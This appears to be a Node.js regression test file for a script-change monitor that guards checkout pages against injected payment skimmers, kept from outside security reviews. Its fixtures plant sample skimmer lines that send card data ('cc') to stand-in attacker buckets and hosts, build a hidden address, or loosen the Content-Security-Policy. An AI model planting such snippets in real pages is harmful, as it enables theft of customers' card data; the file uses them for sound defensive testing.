'use strict';
// Every flaw two outside reviews found in 0.1.0 (2026-12-20), kept as a test.
const test = require('node:test');
const assert = require('node:assert');
const http = require('http');
const fs = require('fs');
const os = require('os');
const path = require('path');
const crypto = require('crypto');
const { execFile } = require('child_process');
const { snapshot, compare, exitCodeFor, scriptKey } = require('../src');
const { hostsIn } = require('../src/hosts');

const JQ = 'jquery()';
const SRI = 'sha384-' + crypto.createHash('sha384').update(JQ).digest('base64');
const st = {};
const reset = () => Object.assign(st, {
  extra: '', sdkid: 'CABCDEFGHIJ1234567890', sri: true, app: 'app()', appStatus: 200,
  csp: "script-src 'self' 'nonce-NONCE' https://ajax.googleapis.com", meta: "default-src 'self'", down: false,
});
const html = () => `<!doctype html><html><head>
<meta http-equiv="Content-Security-Policy" content="${st.meta}">
<script src="/assets/app.js"></script>
<script src="https://ajax.googleapis.com/ajax/libs/jquery/3.7.1/jquery.min.js"${st.sri ? ` integrity="${SRI}" crossorigin="anonymous"` : ''}></script>
<script src="https://analytics.tiktok.com/i18n/pixel/events.js?sdkid=${st.sdkid}"></script>
<script src="https://cdn.jsdelivr.net/npm/legit-widget@1.2.0/dist/w.js"></script>
<script>window.assets="https://legitstore.z13.web.core.windows.net/img/"</script>
${st.extra}
</head><body>Pay</body></html>`;

const realFetch = fetch;
const fakeFetch = async (url, o) => {
  if (url.startsWith('https://ajax.googleapis.com/')) return new Response(JQ, { status: 200 });
  if (url.startsWith('https://analytics.tiktok.com/') || url.startsWith('https://cdn.jsdelivr.net/')) return new Response('lib()', { status: 200 });
  if (/^https:\/\/[a-z0-9-]+\.storage\.googleapis\.com\//.test(url)) return new Response('steal()', { status: 200 });
  return realFetch(url, o);
};

function server() {
  const srv = http.createServer((req, res) => {
    const p = req.url.split('?')[0];
    if (p === '/checkout') {
      if (st.down) { res.writeHead(503); return res.end(); }
      const nonce = crypto.randomBytes(9).toString('base64');
      res.writeHead(200, { 'content-type': 'text/html', ...(st.csp ? { 'content-security-policy': st.csp.replace('NONCE', nonce) } : {}) });
      return res.end(html());
    }
    if (p === '/assets/app.js') { res.writeHead(st.appStatus); return res.end(st.app); }
    res.writeHead(404); res.end();
  });
  return new Promise(r => srv.listen(0, '127.0.0.1', () => r({ srv, url: `http://127.0.0.1:${srv.address().port}/checkout` })));
}

const LV = { info: 1, high: 2, critical: 3 };
const opts = { fetchImpl: fakeFetch, allowPrivate: true };

const BYPASSES = [
  // Grok, flaw 3: another customer's Google Cloud Storage bucket counted as Google.
  ['inline beacon to a Google Cloud Storage bucket', 'critical', () => { st.extra = '<script>new Image().src="https://evilbucket.storage.googleapis.com/c?"+cc</script>'; }],
  ['script from a Google Cloud Storage bucket', 'critical', () => { st.extra = '<script src="https://evilbucket.storage.googleapis.com/x.js"></script>'; }],
  ['path-style bucket named in inline code', 'critical', () => { st.extra = '<script>fetch("https://storage.googleapis.com/evilbucket/c",{method:"POST",body:cc})</script>'; }],
  ['Azure static website named in inline code', 'critical', () => { st.extra = '<script>fetch("https://evil.z1.web.core.windows.net/c")</script>'; }],
  ['another jsDelivr package named in inline code', 'critical', () => { st.extra = '<script>import("https://cdn.jsdelivr.net/npm/evil-pkg/x.js")</script>'; }],
  // Grok, flaw 4: one long pixel id swapped for another, same bytes.
  ['a single long TikTok pixel id swapped', 'high', () => { st.sdkid = 'CZZZZZZZZZZ9999999999'; }],
  // Grok, flaw 6: payment-page controls.
  ['integrity attribute removed, bytes the same', 'high', () => { st.sri = false; }],
  ['Content-Security-Policy header loosened', 'high', () => { st.csp = 'script-src *'; }],
  ['Content-Security-Policy header removed', 'high', () => { st.csp = null; }],
  ['Content-Security-Policy <meta> loosened', 'high', () => { st.meta = '*'; }],
  // Report URI, December 2026: kits add their host to the policy instead of removing it.
  ['a skimmer host added to the CSP header', 'critical', () => { st.csp = "script-src 'self' 'nonce-NONCE' https://ajax.googleapis.com; connect-src 'self' https://evil-cdn.example"; }],
  ['a skimmer host added to the CSP <meta>', 'critical', () => { st.meta = "default-src 'self' *.evil-cdn.example"; }],
];

test('every bypass the outside reviews found is caught', async (t) => {
  reset();
  const { srv, url } = await server();
  try {
    const lock = await snapshot([url], opts);
    assert.deepStrictEqual(compare(lock, await snapshot([url], opts)), [], 'the unchanged page (a new CSP nonce each load) raised something');
    for (const [name, want, plant] of BYPASSES) {
      await t.test(name, async () => {
        reset(); plant();
        const f = compare(lock, await snapshot([url], opts));
        const worst = f.length ? Math.max(...f.map(x => LV[x.level])) : 0;
        assert.ok(worst >= LV[want], `wanted ${want}, got ${f.map(x => x.level + ':' + x.code).join(', ') || 'nothing'}`);
        assert.strictEqual(exitCodeFor(f), 1);
      });
    }

    await t.test('a script that changes to name only a documentation host is HIGH, not CRITICAL (Astra, flaw 3)', async () => {
      reset(); st.app = 'app() // see https://developer.mozilla.org/docs/Web/API';
      const f = compare(lock, await snapshot([url], opts));
      assert.deepStrictEqual(f.map(x => x.level + ':' + x.code), ['high:script_changed_names_doc_host']);
    });

    await t.test('code that hides its host is HIGH, with or without --strict (Grok, flaw 5)', async () => {
      reset(); st.extra = '<script>fetch("https://" + ["evil","example"].join("."))</script>';
      const plain = compare(lock, await snapshot([url], opts));
      // Since 0.3.0 code that builds an address is HIGH without --strict too (third review).
      assert.ok(plain.some(x => x.level === 'high' && x.code === 'inline_builds_address'), plain.map(x => x.code).join(','));
      const strict = compare(lock, await snapshot([url], { ...opts, strict: true }));
      assert.ok(strict.some(x => x.level === 'high' && x.code === 'inline_changed'), strict.map(x => x.code).join(','));
    });

    await t.test('--volatile on this run counts, not only the saved one (Grok)', async () => {
      reset(); st.app = 'app(2)';
      const u = new URL(url);
      const f = compare(lock, await snapshot([url], { ...opts, volatile: [`${u.origin}/assets/app.js`] }));
      assert.deepStrictEqual(f.map(x => x.level + ':' + x.code), ['info:volatile_script_changed']);
    });
  } finally { srv.close(); }
});

test('account ids stay in a script name; session ids still do not', () => {
  assert.notStrictEqual(scriptKey('https://analytics.tiktok.com/e.js?sdkid=CABCDEFGHIJ1234567890'), scriptKey('https://analytics.tiktok.com/e.js?sdkid=CZZZZZZZZZZ9999999999'));
  assert.strictEqual(scriptKey('https://st.dy.com/st?sec=8786363&jsession=zzhbsswvbs1176ai1n6rk31j3oblxr45'), scriptKey('https://st.dy.com/st?sec=8786363&jsession=t45r2xck7d5jbt2a5pebhuoi633e5yus'));
});

test('a package or bucket is named with its host', () => {
  assert.deepStrictEqual([...hostsIn('x("https://cdn.jsdelivr.net/npm/@scope/pkg@1.2.3/a.js")')], ['cdn.jsdelivr.net/npm/@scope']);
  assert.deepStrictEqual([...hostsIn('x("https://storage.googleapis.com/bucket-1/a")')], ['storage.googleapis.com/bucket-1']);
});

test('the command line refuses an incomplete baseline and uses its exit codes (Astra, flaws 2 and 6)', async () => {
  reset();
  const { srv, url } = await server();
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sw-review-'));
  const bin = path.join(__dirname, '..', 'bin', 'scriptwatch.js');
  const run = (...a) => new Promise(r => execFile(process.execPath, [bin, ...a], { cwd: dir }, (err, stdout, stderr) => r({ code: err ? err.code : 0, out: stdout + stderr })));
  const lockFile = path.join(dir, 'scriptwatch.lock.json');
  // These pages name outside hosts the test machine may not reach: only the
  // page and its own script, so the command line can run without fakes.
  const solo = url.replace('/checkout', '/checkout');
  try {
    st.extra = ''; st.appStatus = 503;
    const mini = http.createServer((req, res) => {
      const p = req.url.split('?')[0];
      if (p === '/p') { if (st.down) { res.writeHead(503); return res.end(); } res.writeHead(200, { 'content-type': 'text/html' }); return res.end('<script src="/a.js"></script><script>go()</script>'); }
      if (p === '/a.js') { res.writeHead(st.appStatus); return res.end(st.app); }
      res.writeHead(404); res.end();
    });
    await new Promise(r => mini.listen(0, '127.0.0.1', r));
    const page = `http://127.0.0.1:${mini.address().port}/p`;
    try {
      let r = await run('init', page, '--allow-private');
      assert.strictEqual(r.code, 3, r.out);
      assert.ok(!fs.existsSync(lockFile), 'init wrote a lock file while a script could not be read');
      st.appStatus = 200;
      assert.strictEqual((await run('init', page, '--allow-private')).code, 0);
      const good = fs.readFileSync(lockFile, 'utf8');
      st.appStatus = 503;
      assert.strictEqual((await run('check')).code, 3, 'an unreadable script is exit 3: could not check');
      r = await run('accept', '--yes', '--reason', 'test');
      assert.strictEqual(r.code, 3, r.out);
      assert.strictEqual(fs.readFileSync(lockFile, 'utf8'), good, 'accept overwrote the good baseline');
      st.down = true;
      assert.strictEqual((await run('show', page, '--allow-private')).code, 3, 'show on a page that is down');
      st.down = false; st.appStatus = 200;
      // A webhook that cannot be reached: exit 4.
      st.app = 'changed()';
      assert.strictEqual((await run('check', '--webhook', 'http://127.0.0.1:1/hook')).code, 4);
      // note and inventory (PCI DSS 6.4.3: a reason for every script).
      assert.strictEqual((await run('inventory', '--require-reasons')).code, 1);
      assert.strictEqual((await run('note', page.replace('/p', '/a.js'), 'Store app code, owner: web team')).code, 0);
      assert.strictEqual((await run('inventory', '--require-reasons')).code, 1, 'the in-page script still has no reason');
      assert.strictEqual((await run('note', page + '#inline', 'Starts the store app')).code, 0);
      r = await run('inventory', '--require-reasons');
      assert.strictEqual(r.code, 0, r.out);
      assert.match(r.out, /Store app code, owner: web team/);
      // setup writes the workflow next to the lock file.
      fs.rmSync(lockFile);
      r = await run('setup', page, '--allow-private');
      assert.strictEqual(r.code, 0, r.out);
      const wf = fs.readFileSync(path.join(dir, '.github/workflows/scriptwatch.yml'), 'utf8');
      assert.match(wf, /harvv-hq\/scriptwatch@([0-9a-f]{40} # v|v)\d+\.\d+\.\d+/);
      assert.doesNotMatch(wf.split('\n').filter(l => /^\s*-\s*uses:/.test(l)).join('\n'), /@v0(?![.\d])|@main\b/);
    } finally { mini.close(); }
  } finally { srv.close(); void solo; }
});
